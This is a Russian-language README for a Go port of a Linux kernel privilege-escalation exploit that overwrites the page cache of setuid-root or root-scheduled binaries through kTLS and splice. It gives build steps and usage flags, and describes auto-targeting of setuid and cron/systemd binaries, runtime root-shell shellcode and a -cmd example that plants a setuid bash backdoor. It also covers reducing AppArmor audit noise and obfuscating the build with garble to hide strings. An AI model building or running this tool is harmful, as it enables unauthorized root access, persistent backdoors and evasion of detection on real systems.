# DirtyWrap — Go port

Переписанные на Go версии `DirtyWrap_astra.py` и `DirtyWrap_hardened.py` под
**CVE-2026-145930 «Dirty Wrap»** (kTLS: `tls_sw_sendmsg_locked` доверяет устаревшему
курсору `sg.curr` после `sk_msg_clone()`, `send()` оборачивает кольцо и пишет в
page-cache страницы, добавленные `splice()`; Linux 4.20 `d829e9c4112b` → 7.4-rc6,
фикс `80a141905909`, стабильные 6.1.195 / 6.6.165 / 6.12.122 / 6.18.68 / 7.3.9 / 7.4-rc6).
Только стандартная библиотека (`syscall`), без cgo → один статический бинарник под Linux x86-64.

- `astra/main.go` — точный порт `DirtyWrap_astra.py` (жёстко `/bin/su`, страница 4096, ET_EXEC/ET_DYN).
- `hardened/main.go` — порт `DirtyWrap_hardened.py` + доработки: поиск и перебор setuid-целей,
  поиск shell'а, самоочищающийся shellcode, точечное восстановление page cache, выгрузка модулей,
  `-restore`, `-list`, `-max-stall`, тихий aa-exec.

## Сборка

Нужен только Go (проверено на Go 1.27.5 + garble v0.18.0), кросс-компиляция из Windows/Linux/macOS:

```sh
sh build.sh
```

или вручную из корня `dirtywrap`:

```sh
cd go/hardened && GOOS=linux GOARCH=amd64 CGO_ENABLED=0 go build -trimpath -ldflags "-s -w" -o ../../dw_hardened .
cd ../astra    && GOOS=linux GOARCH=amd64 CGO_ENABLED=0 go build -trimpath -ldflags "-s -w" -o ../../dw_astra .
```

## Использование (`hardened`)

```sh
./dw_hardened                               # цель: $DIRTYWRAP_TARGET или auto (su → passwd → ... + скан)
./dw_hardened -target /usr/bin/passwd       # конкретная цель
./dw_hardened -list                         # показать найденные setuid-root ELF64 цели и выйти
./dw_hardened -shell /usr/bin/bash          # какой shell запускать (по умолчанию авто-поиск)
./dw_hardened -no-clean                     # оригинальный 34-байтный payload (без авто-восстановления)
./dw_hardened -no-unload                    # не выгружать bonding/tls после эксплуатации
./dw_hardened -max-stall 2000               # предел проходов без прогресса на цель (0 = без лимита)
./dw_hardened -restore [-target /bin/su]    # сбросить page cache цели (или всех кандидатов при auto)
./dw_hardened -cmd "cp /bin/bash /var/tmp/.r; chmod 4755 /var/tmp/.r"
./dw_hardened -sched -cmd "id -un > /tmp/o"  # цели, которые root запускает по cron/systemd-таймеру
                                            # неинтерактивно выполнить команду от root (для setuid-цели — сразу,
                                            # для читаемого ELF, который запускает root по таймеру — когда root его выполнит)
```

## Доработки в `hardened`

### 1. Поиск и перебор цели (CVE-2026-145930)

По CVE цель — любой **читаемый ELF64 x86-64**, который при запуске получает root, т.е. setuid-root бинарник.
`-target auto` (по умолчанию) собирает кандидатов в порядке:
1. предпочтительный список: `su`, `passwd`, `chsh`, `chfn`, `newgrp`, `gpasswd`, `sudo`, `pkexec`,
   `mount`/`umount`, `fusermount3`, `ssh-keysign`, `dbus-daemon-launch-helper`, `polkit-agent-helper-1`;
2. скан `/bin /sbin /usr/bin /usr/sbin /usr/local/{bin,sbin}` и рекурсивно `/usr/lib`, `/usr/libexec`,
   `/usr/lib64` (до 4 уровней) на файлы с `setuid`+`owner=root`+`x`;

симлинки резолвятся, дубликаты убираются. Каждый кандидат валидируется (`validateTarget`: ELF64 LSB,
`e_machine=EM_X86_64`, PN_XNUM, PT_LOAD → файловое смещение `e_entry`, payload не выходит за файл).
Если кандидат не проходит или попытка не удалась (стагнация на пропатченном ядре, short read, ошибка
`exec`) — его page cache откатывается через `FADV_DONTNEED` и пробуется следующий.
`-list` показывает все найденные setuid-файлы, включая невалидные, с причиной.
`chrome-sandbox` на Kali — пример non-PIE (`e_entry=0x2980 → entry_off=0x1980`).

### 2. Поиск shell и обобщённый shellcode

Shellcode собирается в рантайме под найденный shell:
`setuid(0); execve(shellPath, [shellPath, args..., CMD], NULL)`.
Поиск: `/bin/sh`, `/usr/bin/sh`, `/bin/dash`, `/bin/bash`, `/bin/ash`, `/bin/zsh`, `/bin/busybox`
(для busybox argv = `["/bin/busybox","sh","-c",CMD]`, интерактивный — `exec /bin/busybox sh`).
`-shell PATH` переопределяет. `-no-clean` по-прежнему использует исходный 34-байтный payload с
захардкоженным `/bin/sh` (предупреждение, если его нет).

### 3. Самоочищающийся shellcode (по умолчанию)

`CMD` = `dd if='<цель>' of=/dev/null iflag=nocache` (`/bin/dd` → `/usr/bin/dd` → `busybox dd`,
fadvise DONTNEED только для цели) → `rmmod bonding; rmmod tls` (только модули, которых не было до
запуска; пути `/sbin/rmmod` → `/usr/sbin/rmmod` → `busybox rmmod`) → `exec <shell>`.
Root-шелл поднимается, а бэкдор в page cache исчезает сразу же.

### 4. `-restore`

`fadvise64(fd, 0, 0, POSIX_FADV_DONTNEED)` (сырой syscall, работает и без root): для явной цели или
для всех найденных кандидатов при auto. Диск не изменяется, кеши остальной системы не трогаются.

### 5. Защита от «полу-порчи» и зависания

- `-max-stall N` (default 2000, `0` = как в оригинале): на пропатченном ядре — выход с ошибкой вместо
  вечного цикла; кандидат откатывается, пробуется следующий.
- При ошибке после начала перезаписи — автоматический fadvise цели + подсказка
  (`echo 3 > /proc/sys/vm/drop_caches`).
- SIGINT/SIGTERM во время перезаписи — best-effort fadvise цели перед выходом.

### 6. Меньше шума в логах

`aa-exec -p rpm ... || unshare ...` только если AppArmor реально ограничивает userns
(`/proc/sys/kernel/apparmor_restrict_unprivileged_userns` == 1, Ubuntu 24.04+) и есть `aa-exec`;
иначе сразу `unshare -Urn ...` — без audit-записи `apparmor="DENIED" ... name="rpm"`.

## Соответствие Python-логике (когда `-no-clean`)

- ELF-парсинг: те же проверки, PN_XNUM, поиск PT_LOAD, расчёт файлового смещения e_entry.
- kTLS: loopback-сокет (127.0.0.1:0 → connect), `setsockopt(TCP_ULP,"tls")`, `setsockopt(SOL_TLS,TLS_TX,40 байт)`.
- Подгрузка `tls.ko`: `unshare -Urn ip l a x type bond 2>/dev/null` (с aa-exec-обёрткой при необходимости).
- Детерминированный маршрут (splice → splice → 16×'C' → splice → splice → send(MSG_MORE))
  и race-маршрут (goroutine-помощник с atomic-хендшейком вместо Python-потока с GIL).
- `first_wrong_byte` → `-1`/`-2`, откат с deterministic на race при отсутствии прогресса.
- В конце `syscall.Exec(target, ...)`.

## Скрытая сборка через garble

```sh
sh build_garble.sh
# внутри:
GOOS=linux GOARCH=amd64 CGO_ENABLED=0 garble -literals -tiny -seed=random \
  build -trimpath -ldflags="-s -w -buildid=" -o dirtywrap_hardened_garble ./hardened
```

- `-seed=random` — случайный seed на каждую сборку (обфусцированные имена/ключи литералов
  разные; garble печатает выбранный seed — его можно передать `-seed=...` для повторяемости);
- `-literals` — строки/литералы шифруются в бинарнике (0 вхождений `DIRTYWRAP_TARGET`,
  `unshare -Urn`, `iflag=nocache`, `apparmor_restrict` в `strings`);
- `-tiny` — вырезает метаданные (файлы/строки/имена функций): `runtime.*` 2190 → 290,
  `main.*` 52 → 6;
- `-trimpath -ldflags "-s -w -buildid="` — без путей, symtab, DWARF, build-id.
  `go version -m` на garble-бинарнике отвечает `unknown`; модуль `dirtywrap` и `hardened/main.go`
  из `strings` исчезают уже от одного garble.
- Версии (обновлено): **Go 1.27.5 + garble v0.18.0** (garble v0.18.0 требует Go ≥ 1.27).
- Опционально `-buildmode=pie`: ELF DYN + ASLR, но бинарник становится динамически связанным
  (`interpreter /lib64/ld-linux-x86-64.so.2`) — теряется статичность.
- garble не скрывает поведение: номера syscall'ов, `setsockopt(TCP_ULP/TLS_TX)`, `splice`
  и запуск `/bin/sh -c ...` видны динамически (strace/audit) и по дизассемблеру.

## Проверено на Kali (ядро 7.2.15+kali-amd64, пользователь durck uid 1000)

- `-list`: все найденные setuid-root кандидаты валидны (на тестовой VM: 47).
- auto: выбран `/usr/bin/su` (1/31) → `uid=0(root)`, `Uid: 0 0 0 0`; сразу после — `su` требует пароль,
  `lsmod` без tls/bonding, новых записей `comm="aa-exec"` в dmesg нет.
- при скрытом `/usr/bin/su`: выбран `/usr/bin/passwd` (1/31) → root; `passwd` работает штатно, `dpkg -V passwd` чисто.
- `-shell /usr/bin/bash` и `-shell /bin/busybox` → root, автоочистка работает.
- `-no-clean`: root, кеш остаётся изменённым; `-restore` (auto, по всем кандидатам) возвращает `su` в норму.

## Диагностика: «cannot open ... permission denied» на всех кандидатах

Если на хосте setuid-бинарники **execute-only** (например mode `4711`, `-rws--x--x` — типично для
ужесточённых дистрибутивов вроде Astra Linux), обычный пользователь не может открыть их на чтение.
Dirty Wrap пишет в page cache через `open(target, O_RDONLY)` + `splice()`, поэтому такой хост
setuid-путём не эксплуатируется (проверка: `ls -l /bin/su /usr/bin/sudo`).
Сканер теперь фильтрует нечитаемые цели (other-read) и сообщает их количество
(`readable setuid-root candidates: N (skipped, not readable: M)`); при 0 читаемых — выходит с пояснением.
Примитив работает с **любым** читаемым ELF, поэтому альтернативная цель — читаемый бинарник,
который root регулярно запускает (cron/systemd unit/timer).

### Почему kTLS может не подниматься без root/userns

В ядре 6.1 (`net/ipv4/tcp_ulp.c`) автозагрузка ULP выглядит так:

```c
if (!ulp && capable(CAP_NET_ADMIN)) {
        rcu_read_unlock();
        request_module("tcp-ulp-%s", name);
```

`capable()` проверяет **initial** user namespace, поэтому непривилегированный
`setsockopt(TCP_ULP,"tls")` модуль `tls` не подгружает (возвращает ENOENT). При этом сам
`request_module` может работать — проверяется открытием `/dev/net/tun`
(`alias char-major-10-200 tun` → в `lsmod` появляется `tun`). Единственный обходной путь —
`unshare -Urn ... type bond` (в новом userns появляется CAP_NET_ADMIN, rtnetlink сам
подгружает `bonding` → `tls`). Поэтому на хосте с `user.max_user_namespaces=0` /
`kernel.unprivileged_userns_clone=0` и незагруженным `tls` хост этим CVE не берётся,
какая бы ни была setuid-цель.

## Режим `-cmd` и «непривилегированная» загрузка tls

- Порядок подключения kTLS: сначала пробуется `setsockopt(TCP_ULP,"tls")` напрямую (ядро может
  автозагрузить `tls.ko` через `request_module`), и только при ошибке выполняется `unshare -Urn ... bond`
  (с подавлением stderr) и повторный `setsockopt`. Если и это не помогло — выход с диагностикой:
  `tls.ko` не загружен и не может быть автозагружен (userns выключены / `request_module` заблокирован),
  плюс подсказки из `/proc/config.gz` (`CONFIG_STATIC_USERMODEHELPER_PATH=""`, `MODULE_SIG_FORCE`,
  `kernel.modules_disabled`). Без `tls` примитив CVE не работает ни на одной цели.
- Скан кандидатов расширен: кроме `/usr/lib*` обходятся `/opt`, `/usr/local`, `/srv` (до 4 уровней) —
  например, `ctxusb` из `/opt/Citrix/ICAClient` (setuid 4555, читаемый).
- `-cmd CMD`: payload не запускает интерактивный шелл, а выполняет `PATH=...; CMD; <dd restore>; <rmmod>`.
  Для setuid-цели команда выполняется сразу от root и page cache тут же восстанавливается.
  Для **не-setuid** читаемого ELF (цель под root-таймер: `systemd-tmpfiles`, `fstrim` и т.п.) payload
  остаётся в page cache и НЕ выполняется нами; ждём, пока root запустит файл (проверка:
  `systemctl list-timers --all`). Замечание: `dd iflag=nocache` (fadvise DONTNEED) восстанавливает
  файлы на обычных ФС (ext4); на tmpfs страницы так не вытесняются.

## Цели по расписанию: `-sched`

Когда читаемых setuid-целей нет (или они не подходят), можно нацелиться на **читаемый ELF, который root
периодически запускает**: page cache подменяется, при следующем root-запуске выполнится наш код.

`-sched` (только с `-target auto`) собирает кандидатов:

- cron: `/etc/crontab`, `/etc/cron.d/*`, root-crontab (`/var/spool/cron/crontabs/root`), `/etc/anacrontab`,
  каталоги run-parts `/etc/cron.{hourly,daily,weekly,monthly}`;
- systemd: `*.timer` из `/etc/systemd/system`, `/lib/systemd/system`, `/usr/lib/systemd/system` →
  связанный `.service` → `ExecStart=` (снимаются префиксы `- @ + ! :`, путь ищется по фиксированному
  search-path systemd); рядом печатается строка из `systemctl list-timers --all` (когда следующий запуск).

Фильтры: регулярный файл с `x`, `o+r`, начинается с ELF-магии; для cron-команд берётся только
**абсолютный путь** без шелл-метасимволов — строки вида `test -x ... || ...` или `[ -x ... ] && ...`
не превращаются в ложные цели `/usr/bin/test` и `/usr/bin/[`. Скрипты (sh/perl) отсеиваются.
`-sched` требует `-cmd CMD` (payload неинтерактивный). В `-list` секция scheduled показывается всегда;
если `-target auto` не нашёл читаемых setuid, в ошибке выводится подсказка с числом найденных
расписанных ELF-целей.

Проверено на Kali: `/etc/cron.d/dwtest` → `* * * * * root /tmp/dw_cron_bin` → `-sched -cmd "id -un > /tmp/o"`
→ cron сработал через 6 с, `o` = `root`, page cache восстановился, `tls/bonding` выгружены.
